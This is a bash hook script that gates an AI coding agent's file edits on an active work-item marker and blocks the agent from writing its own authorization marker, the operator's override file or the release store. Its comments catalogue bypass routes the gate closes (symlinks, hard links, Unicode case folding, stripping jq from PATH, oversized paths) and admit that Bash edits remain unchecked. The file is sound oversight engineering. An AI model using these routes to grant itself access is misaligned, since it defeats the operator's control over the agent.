#!/usr/bin/env bash
# PreToolUse gate (Edit|Write|MultiEdit): a protected path may only be modified
# while a work-item context is active for that project.
#
# Why this exists as code and not as prose: the rule "tracked, trust-boundary or
# production-shipping work goes through the governed process" has been written
# in the global instructions five times and broken five times, always with the
# same rationalization ("it's only a few lines", "I'm just finishing existing
# work"). Prose cannot enforce it, because the moment of violation is exactly
# the moment the prose is not being read. As a precondition on the edit itself
# the rule becomes unrationalizable: the edit either has a work-item context
# attached or it does not happen.
#
# Contract (Claude Code PreToolUse), matcher Edit|Write|MultiEdit|NotebookEdit:
#   stdin  — {"tool_name":"Edit","tool_input":{"file_path":"…"}, …}
#            (NotebookEdit carries notebook_path instead of file_path)
#   exit 0 — allow; exit 2 — deny, with the reason on stderr.
#
# The edited path is resolved the way the kernel would (see hook_abs_path in
# lib.sh): symlinks are followed through to the LAST component and '..' is
# collapsed, so an alias of a protected file — ~/.claude/CLAUDE.md, or
# <repo>/zz/../home/hooks/x — is judged as the file it actually writes.
# Its existing prefix is then re-spelled as stored on disk (hook_canonical_path),
# containment in the project is decided by inode, and the globs are matched
# ASCII case-insensitively, so on a case-insensitive filesystem BOARD.ENV or
# .claude/WORKTREES/<wt>/home/x is judged as the file it writes too; a
# not-yet-existing non-ASCII name is treated as protected (AB#741).
#
# Project declares its protected paths in <toplevel>/.claude/gate.json:
#   {"protected": ["home/**", "scripts/**", ".github/**"]}
# No gate.json (or an empty list) → the project is not gated at all.
#
# The work-item context is <toplevel>/.claude/wi-context.json:
#   {"id": "AB#500", "title": "…", "branch": "feat/…", "runner": "…"}
# It is resolved from the EDITED FILE's toplevel, so it travels with the
# worktree: inheriting a half-finished worktree is a fresh checkpoint, not an
# inherited permission, and a marker in one project never authorizes an edit in
# another.
#
# ONE WRITER PER WORKSPACE (AB#529 / REQ-550). With parallel dispatch, several
# runners work several worktrees at once, and "one writer per workspace" was
# prose — which is to say, it was nothing: the moment of violation is exactly
# the moment nobody is reading the prose. So the marker's optional `runner`
# field is now enforced here:
#
#   marker has no `runner`         → admitted (every pre-AB#529 marker)
#   `runner` present but EMPTY     → admitted, as legacy: an empty string names
#                                    nobody, so there is no holder to protect.
#                                    No privilege is gained by writing one —
#                                    whoever can write the marker at all can
#                                    already write any `runner` they like.
#   `runner` == $RUNNER_ID         → admitted, this is the workspace's writer
#   `runner` != $RUNNER_ID         → DENIED, naming holder and actor
#   `runner` set, RUNNER_ID unset  → DENIED (fail closed)
#
# The unset case is a denial on purpose. An actor that cannot say who it is
# cannot be the holder, and the alternative — treating "unknown" as "probably
# me" — hands the workspace to whoever asks last, which is the exact failure
# this enforces against. The remedies are both cheap and both visible: export
# RUNNER_ID to the marker's value (after checking nobody else is live in that
# worktree), or take the logged override.
#
# What this does NOT do: stop a second actor from editing through Bash, or
# from rewriting the marker through Bash. It is a gate on the edit tools, like
# the rest of this hook — the marker is still the grant.
#
# THE EDIT TOOLS NEVER WRITE THE MARKER (AB#986). Writing a marker is how a
# session grants itself protected-path access, so an edit-tool write to
# .claude/wi-context.json — or to the drain's .claude/.wi-context.* temp file,
# which becomes the marker by rename — is refused in EVERY project, gated or
# not, before anything else is judged; CLAUDE_GATE_OVERRIDE does not apply. The
# drain writes the marker through the shell (change-flow.md § The work-item
# marker), which this hook does not see: that is a documented residual, not a
# claim. The name is checked as resolved AND as given (no link followed), and
# the project's own marker and .claude are also matched BY INODE, so a write
# through a symlink to the marker, through a symlinked marker or .claude, to a
# hard link of the marker, or to the in-project target of a symlinked marker or
# .claude is refused too. A link can still name a file outside the project
# (or outside every project) that no check here can tie to it, so the READ
# side closes the class: a marker reached through a link — a symlinked .claude
# or marker, or a marker with another hard link — is no work-item context.
#
# Escape hatch: CLAUDE_GATE_OVERRIDE=1 allows the edit — and records it. An
# unlogged override would convert this gate back into prose within a week.
#
# FAILS OPEN on its own faults (unreadable/unparseable gate.json). A gate that
# fails closed on a typo bricks every session in the project, which guarantees
# it gets deleted. The fault is recorded instead.
#
# FAILS CLOSED WITHOUT jq IN A GATED PROJECT (AB#986). jq is a host
# prerequisite, not part of the project's declaration, and a gate that a missing
# tool switches off can be switched off by anyone who controls PATH. Without jq
# the edited path is found by hook_nojq_tool_paths and the edit is refused when
# its git toplevel holds a .claude/gate.json other than the literal empty
# declaration {"protected":[]} — the declaration cannot be read, so every path
# in it is treated as protected (CLAUDE_GATE_OVERRIDE=1 still applies, and is
# recorded: one record per gated path, naming its project and its RESOLVED path
# under it, so './' or '..' padding cannot push the file name past the log's
# field cut). A project that declares nothing, by no
# gate.json or by that empty list, is allowed, loudly, as is any edit outside a
# gated project, so it stays usable on a machine without jq. The marker,
# override-authorization and release-store refusals hold without jq as well.
#
# EVERY PATH FIELD OF THE CALL IS JUDGED (AB#1037, SR-36), with jq or without: the
# override-authorization, marker and release-store refusals apply to each
# file_path, notebook_path and path the document holds, so a harmless first
# field does not carry a second one past them (_refuse_path_field, called for
# each by both paths). The project's own gate.json is judged for every field only
# without jq; with jq it is judged for the field the edit is about (the first
# non-empty of tool_input's file_path, notebook_path and path) — unenforced for
# another field that names a protected path.
#
# Both paths are COST BOUNDED: a path longer than HOOK_PATH_MAX bytes is refused
# unresolved, and the jq-free parser is linear in the document and refuses a
# call whose path fields together run past HOOK_NOJQ_PATHS_MAX bytes or
# HOOK_NOJQ_MAX_MEMBERS fields (hook_nojq_tool_paths), so resolving them all
# costs no more than the longest single path. With jq the same two bounds hold
# for the distinct paths of one call (_refuse_other_path_fields). A jq that runs
# but cannot stream (--stream fails, or is ignored) leaves no field unjudged:
# the jq-free parser finds them instead, under its own bounds (SR-37).

set -uo pipefail

# --verdict (AB#1055): with this one argument the hook ends every run with ONE
# closed-vocabulary line as the LAST thing on stderr,
#     VERDICT: allow|deny|fault <reason>
# so a caller that asks (scripts/onboard/record.sh) reads the gate's judgement
# instead of inferring it from an exit code, which cannot tell "allowed" from
# "failed open" (both exit 0). Claude Code never passes an argument to a hook,
# so a normal run is byte for byte what it was: same exits, same stderr, same
# log. Every exit in this file goes through gate_exit, so none is left without
# a verdict. A run that ends without the line (a crash, a syntax error) is a
# run that gave none, which the caller must not read as an allowance.
#
#   allow   exit 0   no-path no-gate not-protected marker-ok outside-project
#                    override
#   deny    exit 2   protected-no-marker unjudged-name workspace-held
#                    unresolvable-path path-too-long override-authorization
#                    marker-write release-store no-jq-gated no-jq-path-bound
#                    no-jq-undecodable-path
#   fault   exit 0   no-jq path-unresolved no-toplevel bad-gate-json
VERDICT_MODE=0
[ "${1:-}" != "--verdict" ] || VERDICT_MODE=1
# DEFERRED: AB#1084 (R4, R7)
gate_exit() {  # gate_exit <exit code> <allow|deny|fault> <reason>
  if [ "$VERDICT_MODE" -eq 1 ]; then printf 'VERDICT: %s %s\n' "$2" "$3" >&2; fi
  exit "$1"
}

HOOK_DIR="$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck disable=SC1091  # sibling helper, resolved at runtime
. "$HOOK_DIR/lib.sh"

input="$(cat)"

HAVE_JQ=1
# A jq that is found but does not RUN with HOME=/dev/null (a version-manager shim)
# is no jq: every call would fail and read as "no match" (AB#1054).
if ! hook_jq_runs; then
  HAVE_JQ=0
  # (a jq that is simply absent is named by the no-jq path's own messages)
  if type -P jq >/dev/null 2>&1; then
    echo "gate-tracked-edit: $(hook_jq_cause) — judging as if jq were missing." >&2
  fi
fi

# _log_deny <project> <path> <reason> <tool> — evidence for a refusal. Callers
# pass a STATIC <reason>. Without jq the record is hand-built
# (hook_log_raw_event), which strips and cuts <project>, <path> and <tool>.
# Once the path is resolved, callers pass the RESOLVED path ($abs): the record
# keeps only the first HOOK_LOG_FIELD_MAX bytes, and './' or '..' padding in
# the path as given would push the file's name past them (AB#986 S9). A path
# refused BEFORE it is resolved (over HOOK_PATH_MAX, or unresolvable) is
# recorded as given: nothing is written, and there is no resolved name.
_log_deny() {
  if [ "$HAVE_JQ" -eq 1 ]; then
    hook_log_event deny gate-tracked-edit "$1" "$2" "$3" "$4"
  else
    hook_log_raw_event deny gate-tracked-edit "$3" "$1" "$2" "$4"
  fi
}

# _resolve <file> — sets abs, spelling_verified, _a_dir and _a_leaf. Refuses
# (exit 2) a path that cannot be safely resolved; returns 1 when there is
# nothing to judge.
_resolve() {
  local resolve_rc
  if hook_path_too_long "$1"; then
    # Resolution walks the path component by component, in time that grows
    # faster than its length, and a hook the harness kills on its timeout lets
    # the edit through. No filesystem takes a path this long (AB#986 S1).
    _log_deny "${PWD}" "$1" \
      "path longer than $HOOK_PATH_MAX bytes, which no filesystem takes — not resolved, failing closed (AB#986)" "$tool"
    echo "BLOCKED: the edited path is longer than $HOOK_PATH_MAX bytes, longer than any path a filesystem takes, so the tracked-edit gate does not resolve it. Edit the real path instead." >&2
    gate_exit 2 deny path-too-long
  fi
  abs="$(hook_canonical_path "$1")"
  resolve_rc=$?
  if [ "$resolve_rc" -eq 2 ]; then
    # An embedded newline, a symlink loop, or an unreadable link: the path cannot
    # be resolved, so it cannot be judged. Unlike a typo'd gate.json this is
    # attacker-shaped input, not an operator mistake, so it fails CLOSED.
    _log_deny "${PWD}" "$1" \
      "path could not be safely resolved (embedded newline, symlink loop, or unreadable link) — failing closed" "$tool"
    echo "BLOCKED: '$1' could not be safely resolved (embedded newline, symlink loop, or unreadable link), so the tracked-edit gate cannot judge it. Edit the real path instead." >&2
    gate_exit 2 deny unresolvable-path
  fi
  # 3 = resolved, but the existing part of the path could not be re-spelled from
  # the filesystem (no usable realpath), so none of its spelling is verified and
  # every non-ASCII name in it is treated as unjudgeable below (AB#741).
  spelling_verified=1
  case "$resolve_rc" in
    0) ;;
    3) spelling_verified=0 ;;
    *) return 1 ;;
  esac
  _a_dir="${abs%/*}"
  [ -n "$_a_dir" ] || _a_dir="/"
  _a_leaf="${abs##*/}"
  return 0
}

# _refuse_override_authorization <file>
#
# The runtime-currency bypass authorization (AB#698 / REQ-711) is the Operator's
# to create, never the agent's — whatever project, marker or override is in
# effect. permissions.deny names its literal path; this catches an ALIAS. The
# directory is compared with ~/.claude BY INODE, so a symlinked directory, a
# letter case or a Unicode fold of any component on the way is the same
# directory (AB#741); the name is then refused when it is gate-override.json in
# any ASCII case, when it is already that file under another stored spelling, or
# when it is a NON-ASCII name with no stored spelling to recover (not yet
# existing, or no realpath): APFS folds e.g. gate-override.j<U+017F>on onto the
# authorization and that folding is not emulated. Only DIRECT children of
# ~/.claude are concerned. Not an escape-hatch candidate: CLAUDE_GATE_OVERRIDE
# does not apply.
#
# The directory test is builtins only (-d, -ef: no fork), so every other edit
# pays two stat calls here. It is deliberately NOT keyed on the parent's NAME:
# $abs is fully resolved, and where ~/.claude is a symlink (to a dotfiles
# checkout, say) the resolved parent is named anything at all. Sets _same_dir
# (the edited file sits directly in ~/.claude), which the marker refusal reuses.
_refuse_override_authorization() {
  local _ovr_dir _ovr_why
  _same_dir=0
  if [ -n "${HOME:-}" ]; then
    if [ -d "$HOME/.claude" ]; then
      [ -d "$_a_dir" ] && [ "$_a_dir" -ef "$HOME/.claude" ] && _same_dir=1
    else
      # No ~/.claude directory — absent, or a DANGLING symlink: this write may
      # create it. Compare with where it would be (hook_abs_path follows a
      # dangling link to its target): the deepest existing ancestors by inode,
      # the not-yet-existing names one by one (hook_maybe_same_path).
      _ovr_dir="$(hook_abs_path "$HOME/.claude")" &&
        hook_maybe_same_path "$_a_dir" "$_ovr_dir" && _same_dir=1
    fi
  fi
  [ "$_same_dir" -eq 1 ] || return 0
  _ovr_why=""
  if [ "$(hook_lc "$_a_leaf")" = "gate-override.json" ] ||
     { [ -e "$abs" ] && [ "$abs" -ef "$HOME/.claude/gate-override.json" ]; }; then
    _ovr_why=is
  elif hook_has_non_ascii "$_a_leaf" && { [ ! -e "$abs" ] || [ "$spelling_verified" -eq 0 ]; }; then
    _ovr_why=may
  fi
  if [ "$_ovr_why" = is ]; then
    _log_deny "${PWD}" "$abs" \
      "write to the runtime-currency override authorization — only the Operator creates it (AB#698)" "$tool"
    echo "BLOCKED: '$1' is the runtime-currency override authorization. Only the Operator creates it, in their own terminal — never the agent." >&2
    gate_exit 2 deny override-authorization
  elif [ "$_ovr_why" = may ]; then
    _log_deny "${PWD}" "$abs" \
      "non-ASCII name in ~/.claude that a case-insensitive filesystem could fold onto the runtime-currency override authorization — refused, not judged (AB#698, AB#741)" "$tool"
    echo "BLOCKED: '$1' is refused because its non-ASCII name, on a case-insensitive filesystem, could fold onto the runtime-currency override authorization (~/.claude/gate-override.json), which only the Operator creates. Use an ASCII name for any other file there." >&2
    gate_exit 2 deny override-authorization
  fi
}

# _deny_marker_write <file> <project> <how> — refuse an edit-tool write of a
# work-item context marker (AB#986). <how> says why the write is one. The
# record names the resolved path ($abs), the message the path as given.
_deny_marker_write() {
  _log_deny "$2" "$abs" \
    "edit-tool write to a work-item context marker — the edit tools never write it (AB#986)" "$tool"
  cat >&2 <<MSG
BLOCKED: '$1' $3.

The marker is the grant the tracked-edit gate reads: a session that could write
it with an edit tool could grant itself protected-path access. So the edit tools
never write it, in any project. The drain writes it when it claims a work item
(home/skills/drain/references/change-flow.md § The work-item marker) and removes
it when the item is done. CLAUDE_GATE_OVERRIDE does not apply here.
MSG
  gate_exit 2 deny marker-write
}

# _marker_how <dir> <leaf> — sets _mk_how (empty: not a marker write) for a
# file named <leaf> directly in <dir>, a .claude directory: named
# wi-context.json or .wi-context.* in any ASCII case, the marker beside it by
# inode (a hard link), or a NON-ASCII name with no stored spelling to recover
# that could fold onto wi-context.json (APFS folds wi-context.j<U+017F>on onto
# it). A non-ASCII name cannot fold onto a temp name its ASCII spelling does not
# already match: no character folds or decomposes onto any of '.wi-context.',
# the only fixed part of that name.
_marker_how() {
  local lc_leaf
  _mk_how=""
  lc_leaf="$(hook_lc "$2")"
  case "$lc_leaf" in
    wi-context.json) _mk_how="is a work-item context marker (.claude/wi-context.json)" ;;
    .wi-context.*) _mk_how="is a work-item context marker temp file (.claude/.wi-context.*), which becomes the marker by rename" ;;
  esac
  if [ -z "$_mk_how" ] && [ -e "$abs" ] && [ -e "$1/wi-context.json" ] &&
     [ "$abs" -ef "$1/wi-context.json" ]; then
    _mk_how="is another name of the work-item context marker beside it (.claude/wi-context.json)"
  fi
  if [ -z "$_mk_how" ] && hook_has_non_ascii "$2" &&
     { [ ! -e "$abs" ] || [ "$spelling_verified" -eq 0 ]; } &&
     hook_maybe_same_name "$2" "wi-context.json"; then
    _mk_how="is a non-ASCII name that a case-insensitive filesystem could fold onto the work-item context marker (.claude/wi-context.json)"
  fi
}

# _lexical <file> — <file> made absolute against $PWD and its '.' and '..'
# collapsed by NAME, no link followed, into _lx_dir and _lx_leaf. Builtins only.
_lexical() {
  local p="$1" seg out="" IFS=/
  local segs=()
  case "$p" in
    /*) ;;
    *) p="$PWD/$p" ;;
  esac
  read -r -a segs <<<"$p"
  for seg in ${segs[@]+"${segs[@]}"}; do
    case "$seg" in
      ''|.) continue ;;
      ..) out="${out%/*}"; continue ;;
    esac
    out="$out/$seg"
  done
  _lx_leaf="${out##*/}"
  _lx_dir="${out%/*}"
  [ -n "$_lx_dir" ] || _lx_dir="/"
}

# _refuse_marker_by_name <file> — the edited file is a marker write (_marker_how)
# in a .claude directory found BY NAME, twice: as resolved (its stored name, or
# ~/.claude by inode), and as GIVEN, with no link followed (AB#986 S2). The
# second catches a write through a symlinked .claude, or through a marker that
# is itself a symlink, whose resolved directory is named anything at all and
# may lie outside every project.
_refuse_marker_by_name() {
  local lc_dir
  lc_dir="$(hook_lc "${_a_dir##*/}")"
  if [ "$lc_dir" = ".claude" ] || [ "$_same_dir" -eq 1 ]; then
    _marker_how "$_a_dir" "$_a_leaf"
    [ -z "$_mk_how" ] || _deny_marker_write "$1" "${PWD}" "$_mk_how"
  fi
  _lexical "$1"
  case "${_lx_dir##*/}" in
    [.][Cc][Ll][Aa][Uu][Dd][Ee])
      _marker_how "$_lx_dir" "$_lx_leaf"
      [ -z "$_mk_how" ] ||
        _deny_marker_write "$1" "${PWD}" "$_mk_how, as written (the path reaches it through a link)"
      ;;
  esac
  return 0
}

# _refuse_marker_of_project <file> — the project's own marker, matched BY INODE
# (or, for a dangling link, by where the write would land):
#   * the project's .claude is a SYMLINK and the edited file sits directly in
#     the directory it names, under a marker name (AB#986 S2): .claude -> cfg
#     makes cfg/wi-context.json the marker;
#   * the MARKER is itself a link — a symlink or hard link to docs/ctx.json
#     makes an edit of docs/ctx.json a marker write. (A write through a symlink
#     pointing AT the marker resolves to it and was refused by name already.)
# A link whose target lies outside the project is not seen from that target's
# side here; such a marker is no context either way (the read side below).
_refuse_marker_of_project() {
  local mk="$top/.claude/wi-context.json" mk_abs cl_abs
  if [ -L "$top/.claude" ] && cl_abs="$(hook_abs_path "$top/.claude")" &&
     hook_maybe_same_path "$_a_dir" "$cl_abs"; then
    _marker_how "$top/.claude" "$_a_leaf"
    [ -z "$_mk_how" ] ||
      _deny_marker_write "$1" "$top" "$_mk_how: $top/.claude is a link to the directory it is in"
  fi
  if [ -L "$mk" ]; then
    mk_abs="$(hook_canonical_path "$mk")"
    case $? in 0|3) ;; *) return 0 ;; esac
    hook_maybe_same_path "$abs" "$mk_abs" || return 0
  elif [ -e "$mk" ] && [ -e "$abs" ] && [ "$abs" -ef "$mk" ]; then
    :
  else
    return 0
  fi
  _deny_marker_write "$1" "$top" "is the work-item context marker of $top under another name (a link)"
}

# _refuse_release_store_write <file>
#
# The release store (AB#1037): the harness in effect is a release exported into
# <store>/releases/<tag>, which every ~/.claude link resolves into, and no edit
# tool writes there — through a ~/.claude alias, <store>/current, or the
# physical path. It holds no .git, so the toplevel lookup would allow it; both
# decision paths (with jq, and _nojq_decide) call this before that lookup.
# Candidates: CLAUDE_HARNESS_STORE when absolute, the default ~/.claude-harness,
# and the store this hook itself runs from (found by its physical path, so a
# non-default store is covered even where the variable is not exported). Each is
# compared BY INODE with every ancestor of the resolved path (hook_rel_under).
# Fails closed; CLAUDE_GATE_OVERRIDE does not apply: only install.sh writes a
# release. A candidate that does not exist YET (or is a dangling link) is
# covered too (CR-13): it is where install.sh will create the store, so an edit
# tool creating it — or a forged releases/<tag>, manifest, current link or lock
# in it — is refused the same way. Its deepest existing ancestor is compared by
# inode, the names below it one by one (hook_maybe_same_name).
_refuse_release_store_write() {
  local _self _s _sp _tail _base _below _x _y _in_store
  local _stores=()
  # DEFERRED: AB#1056 (R25)
  case "${CLAUDE_HARNESS_STORE:-}" in
    /*) _stores+=("$CLAUDE_HARNESS_STORE") ;;
  esac
  [ -z "${HOME:-}" ] || _stores+=("$HOME/.claude-harness")
  _self="$(cd -P -- "$HOOK_DIR" 2>/dev/null && pwd)" || _self=""
  case "$_self" in
    */releases/*/home/hooks)
      _s="${_self%/releases/*/home/hooks}"
      [ -L "$_s/current" ] && _stores+=("$_s")
      ;;
  esac
  # DEFERRED: AB#1056 (R24)
  for _s in ${_stores[@]+"${_stores[@]}"}; do
    _in_store=0
    if [ -d "$_s" ]; then
      hook_rel_under "$abs" "$_s" >/dev/null && _in_store=1
    elif _sp="$(hook_abs_path "$_s")"; then
      _tail="$(hook_missing_tail "$_sp")"
      if [ -n "$_tail" ]; then
        _base="${_sp%/"$_tail"}"
        [ -n "$_base" ] || _base="/"
        if _below="$(hook_rel_under "$abs" "$_base")"; then
          _in_store=1
          while [ -n "$_tail" ]; do
            _x="${_tail%%/*}" _y="${_below%%/*}"
            # Names of different lengths with no non-ASCII byte cannot fold onto
            # each other: decided without a fork (every edit under the store's
            # parent passes here).
            if [ -z "$_below" ] \
               || { [ "$_x" != "$_y" ] && [ "${#_x}" -ne "${#_y}" ] && ! hook_has_non_ascii "$_x$_y"; } \
               || { [ "$_x" != "$_y" ] && ! hook_maybe_same_name "$_x" "$_y"; }; then
              _in_store=0
              break
            fi
            case "$_tail" in */*) _tail="${_tail#*/}" ;; *) _tail="" ;; esac
            case "$_below" in */*) _below="${_below#*/}" ;; *) _below="" ;; esac
          done
        fi
      fi
    fi
    [ "$_in_store" -eq 1 ] || continue
    _log_deny "${PWD}" "$abs" \
      "write into the release store — only install.sh writes a release (AB#1037)" "$tool"
    echo "BLOCKED: '$1' lies in the release store ($_s), which holds the harness in effect. Only install.sh writes there: change the harness in a workspace, release it, and roll the release out (bash scripts/install.sh --release <tag>)." >&2
    gate_exit 2 deny release-store
  done
  return 0
}

# _refuse_path_field <file> — the refusals that hold for ANY path field of a
# call, in their one order, for both decision paths. Exits on a refusal. Sets
# what _resolve sets, and top. Returns 0; 1 when the path does not resolve to
# anything to judge; 2 when it lies in no git work tree.
_refuse_path_field() {
  top=""
  _resolve "$1" || return 1
  _refuse_override_authorization "$1"
  _refuse_marker_by_name "$1"
  _refuse_release_store_write "$1"
  # DEFERRED: AB#747 — a failed lookup (inside .git/, or a planted .git with no work tree) allows; a valid planted .git re-roots the path into a nested project, allowed as no-gate below when it has no gate.json.
  top="$(hook_git_toplevel "$abs")" || top=""
  [ -n "$top" ] || return 2
  _refuse_marker_of_project "$1"
  return 0
}

# _path_bytes <path> — its length in BYTES, into _pb (no fork).
_path_bytes() { local LC_ALL=C; _pb=${#1}; }

# _refuse_other_path_fields <file> — with jq: _refuse_path_field for every path
# field of the call but <file>, the one already judged (SR-36). The fields are
# the ones the jq-free parser finds: every string member named file_path,
# notebook_path or path, at any depth, a repeated key included (--stream sees
# each occurrence, where a plain query sees only the last). What it resolves is
# local, so the caller goes on with <file>'s own. More distinct paths, or more
# bytes of them, than the jq-free parser takes are refused unresolved: a hook
# the harness kills on its timeout lets the edit through.
#
# When --stream fails, although plain jq read the call, that parser itself finds
# the fields (SR-37); so it does for a jq that ignores --stream, which hands the
# filter the document where every event is an array. A call past its bounds is
# refused, and so is one with a field it cannot decode, after the others.
_refuse_other_path_fields() {
  local c line seen dup out n=0 total _pb prc=0 nl=$'\n'
  local abs spelling_verified _a_dir _a_leaf _same_dir _mk_how _lx_dir _lx_leaf top
  local others=()
  # A path holding a newline is marked (N) and handed on with one: _resolve
  # refuses it, as it does the caller's.
  out="$(printf '%s' "$input" | jq -r --stream '
      if type == "array" then . else error("not a --stream event") end
      | select(length == 2 and (.[1] | type) == "string")
      | .[0][-1] as $k
      | select($k == "file_path" or $k == "notebook_path" or $k == "path")
      | .[1] | select(length > 0)
      | if contains("\n") then "N" + (split("\n") | join(" ")) else "P" + . end' 2>/dev/null)" || {
    out=""
    hook_nojq_tool_paths "$input" || prc=$?
    if [ "$prc" -eq 2 ]; then
      _log_deny "${PWD}" "$1" \
        "jq --stream failed and the tool call is past what the jq-free parser judges (a path field over $HOOK_PATH_MAX bytes, over $HOOK_NOJQ_MAX_MEMBERS path fields, or path fields over $HOOK_NOJQ_PATHS_MAX bytes together) — failing closed (AB#1037)" "$tool"
      echo "BLOCKED: the jq on PATH cannot read this tool call with --stream, and the call carries a path field over $HOOK_PATH_MAX bytes, over $HOOK_NOJQ_MAX_MEMBERS path fields, or path fields over $HOOK_NOJQ_PATHS_MAX bytes together, more than the tracked-edit gate judges without it. Install a jq that supports --stream." >&2
      gate_exit 2 deny path-too-long
    fi
    for c in ${HOOK_NOJQ_PATHS[@]+"${HOOK_NOJQ_PATHS[@]}"}; do
      case "$c" in
        "") ;;
        *"$nl"*) out+="N${c//$nl/ }$nl" ;;
        *) out+="P$c$nl" ;;
      esac
    done
  }
  _path_bytes "$1"
  total=$_pb
  [ -z "$1" ] || n=1
  while IFS= read -r line; do
    [ -n "$line" ] || continue
    c="${line#?}"
    case "$line" in N*) c="$c"$'\n' ;; esac
    dup=0
    for seen in "$1" ${others[@]+"${others[@]}"}; do
      [ "$seen" != "$c" ] || { dup=1; break; }
    done
    [ "$dup" -eq 0 ] || continue
    others+=("$c")
    n=$((n + 1))
    _path_bytes "$c"
    total=$((total + _pb))
    if [ "$n" -gt "$HOOK_NOJQ_MAX_MEMBERS" ] || [ "$total" -gt "$HOOK_NOJQ_PATHS_MAX" ]; then
      _log_deny "${PWD}" "$c" \
        "the tool call holds more than $HOOK_NOJQ_MAX_MEMBERS distinct paths, or more than $HOOK_NOJQ_PATHS_MAX bytes of them — not resolved, failing closed (AB#1037)" "$tool"
      echo "BLOCKED: this tool call holds more than $HOOK_NOJQ_MAX_MEMBERS distinct paths in its path fields, or more than $HOOK_NOJQ_PATHS_MAX bytes of them, more than the tracked-edit gate judges. No edit names more than one." >&2
      gate_exit 2 deny path-too-long
    fi
  done <<<"$out"
  for c in ${others[@]+"${others[@]}"}; do
    _refuse_path_field "$c" || true
  done
  if [ "$prc" -ne 0 ]; then
    _log_deny "${PWD}" "$1" \
      "jq --stream failed and a path field holds a JSON escape that cannot be decoded without it — failing closed (AB#1037)" "$tool"
    echo "BLOCKED: the jq on PATH cannot read this tool call with --stream, and one of its path fields holds an escaped character that cannot be decoded without it, so the tracked-edit gate cannot tell which file it names. Install a jq that supports --stream." >&2
    gate_exit 2 deny unresolvable-path
  fi
  return 0
}

# _gate_provably_empty <gate.json> — without jq: 0 only when the file is, byte
# for byte, one object whose ONLY member is "protected" holding an empty array
# ({"protected":[]}, JSON whitespace between any tokens). That declares nothing,
# so the project is not gated (REQ-478). Anything else — another member, an
# escaped key, a NUL, over 1 KB, an unreadable file — cannot be shown to declare
# nothing without a JSON parser, so it is not: the project stays gated.
_gate_provably_empty() {
  local LC_ALL=C doc="" ws=$'[ \t\n\r]*'
  local re="^${ws}[{]${ws}\"protected\"${ws}:${ws}[[]${ws}[]]${ws}[}]${ws}\$"
  # read returns 0 only when it stopped at a NUL or at the 1024-byte cap.
  IFS= read -r -d '' -n 1024 doc <"$1" 2>/dev/null && return 1
  [[ "$doc" =~ $re ]]
}

# _nojq_gated <top> — <top> holds a .claude/gate.json that, without jq, cannot
# be shown to declare no protected paths.
_nojq_gated() {
  [ -f "$1/.claude/gate.json" ] && ! _gate_provably_empty "$1/.claude/gate.json"
}

# _nojq_log_gated <event> <reason> — one record per gated path field: its
# project and its resolved path under it (AB#986 S9), or, when the call named no
# path, the session's project alone. At most HOOK_NOJQ_MAX_MEMBERS records.
_nojq_log_gated() {
  local i
  if [ "${#gated_tops[@]}" -eq 0 ]; then
    hook_log_raw_event "$1" gate-tracked-edit "$2" "$gated" "" "$tool"
    return 0
  fi
  for (( i = 0; i < ${#gated_tops[@]}; i++ )); do
    hook_log_raw_event "$1" gate-tracked-edit "$2" "${gated_tops[i]}" "${gated_files[i]}" "$tool"
  done
}

# _nojq_decide — the whole decision when jq is missing (AB#986). Exits.
# DEFERRED: AB#1081
_nojq_decide() {
  local re='"tool_name"[[:space:]]*:[[:space:]]*"([A-Za-z]+)"' c n=0 gated="" rel undecodable=0 pwd_top prc=0
  local gated_tops=() gated_files=()
  tool=""
  [[ "$input" =~ $re ]] && tool="${BASH_REMATCH[1]}"
  hook_nojq_tool_paths "$input" || prc=$?
  if [ "$prc" -eq 2 ]; then
    # Past the jq-free parser's cost bound: no real call is (AB#986 S1).
    hook_log_raw_event deny gate-tracked-edit \
      "jq is not on PATH and the tool call is past what the jq-free parser judges (a path field over $HOOK_PATH_MAX bytes, over $HOOK_NOJQ_MAX_MEMBERS path fields, or path fields over $HOOK_NOJQ_PATHS_MAX bytes together) — failing closed (AB#986)" \
      "${PWD}" "" "$tool"
    echo "BLOCKED: jq is not on PATH, and this tool call carries a path field over $HOOK_PATH_MAX bytes, over $HOOK_NOJQ_MAX_MEMBERS path fields, or path fields over $HOOK_NOJQ_PATHS_MAX bytes together, more than the tracked-edit gate judges without jq. Install jq, or start the session from a shell whose PATH includes it." >&2
    gate_exit 2 deny no-jq-path-bound
  fi
  [ "$prc" -eq 0 ] || undecodable=1
  for c in ${HOOK_NOJQ_PATHS[@]+"${HOOK_NOJQ_PATHS[@]}"}; do
    [ -n "$c" ] || continue
    n=$((n + 1))
    _refuse_path_field "$c" || continue
    if _nojq_gated "$top"; then
      [ -n "$gated" ] || gated="$top"
      # The resolved path, not the path as given (AB#986 S9).
      if ! rel="$(hook_rel_under "$abs" "$top")" || [ -z "$rel" ]; then rel="$abs"; fi
      gated_tops+=("$top")
      gated_files+=("$rel")
    fi
  done
  if [ "$undecodable" -eq 1 ]; then
    hook_log_raw_event deny gate-tracked-edit \
      "jq is not on PATH and the edited path holds a JSON escape that cannot be decoded without it — failing closed (AB#986)" \
      "${PWD}" "" "$tool"
    echo "BLOCKED: jq is not on PATH, and the edited path holds an escaped character that cannot be decoded without it, so the tracked-edit gate cannot tell which file this writes. Install jq, or start the session from a shell whose PATH includes it." >&2
    gate_exit 2 deny no-jq-undecodable-path
  fi
  # No path found at all: judge by where the session runs.
  if [ "$n" -eq 0 ] && pwd_top="$(git -C "$PWD" rev-parse --show-toplevel 2>/dev/null)" &&
     [ -n "$pwd_top" ] && _nojq_gated "$pwd_top"; then
    gated="$pwd_top"
  fi
  if [ -z "$gated" ]; then
    hook_require_jq gate-tracked-edit
    gate_exit 0 fault no-jq
  fi
  if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
    _nojq_log_gated override \
      "edit in a project whose .claude/gate.json may declare protected paths, with jq not on PATH, under CLAUDE_GATE_OVERRIDE=1 (AB#986)"
    gate_exit 0 allow override
  fi
  _nojq_log_gated deny \
    "jq is not on PATH and the edit is in a project whose .claude/gate.json may declare protected paths — failing closed (AB#986)"
  cat >&2 <<MSG
BLOCKED: jq is not on PATH, and this edit is in $gated, whose .claude/gate.json
declares protected paths, or cannot be shown without jq to declare none.

Without jq the tracked-edit gate cannot read that declaration, or the work-item
context in .claude/wi-context.json, so it cannot judge the edit. In a gated
project it refuses it rather than allow it unjudged: a gate that a missing tool
switches off is a gate anyone who controls PATH can switch off. (Only the
literal empty declaration, {"protected":[]}, is read without jq.)

